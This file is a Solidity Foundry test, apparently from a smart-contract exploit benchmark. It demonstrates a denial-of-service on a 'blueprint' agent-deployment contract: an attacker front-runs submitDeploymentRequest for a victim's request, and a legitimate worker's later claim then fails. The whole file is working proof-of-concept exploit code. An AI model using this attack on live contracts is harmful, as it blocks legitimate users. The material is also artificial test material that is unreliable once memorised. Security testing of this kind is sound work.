// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L06_r1 is ExhibitHarness {
    function _createAgent(address victim, bytes32 pid, uint256 tokenId) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithWhitelistUsers(
            pid, "base64Proposal", address(0), "https://server", tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victimA = vm.addr(0xB0B1);
        address victimB = vm.addr(0xB0B2);
        address legitWorker = vm.addr(0xC0C1);
        address attacker = vm.addr(0xA77);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victimA, 1);
        nft.mint(victimB, 2);
        blueprint.addWhitelistAddress(victimA);
        blueprint.addWhitelistAddress(victimB);

        bytes32 pidA = bytes32(uint256(1));
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqA = _createAgent(victimA, pidA, 1);
        bytes32 reqB = _createAgent(victimB, pidB, 2);

        _attacker(attacker);
        _victim(victimA);
        _victim(victimB);

        bytes memory claimA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidA, reqA
        );
        vm.prank(legitWorker);
        bool okBefore = _probe("workerClaim", address(blueprint), claimA);
        assertTrue(okBefore, "legit claim before attack failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        bytes memory claimB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidB, reqB
        );
        vm.prank(legitWorker);
        bool okAfter = _probe("workerClaim", address(blueprint), claimB);
        assertFalse(okAfter, "legit claim after attack succeeded - no DoS");
    }
}
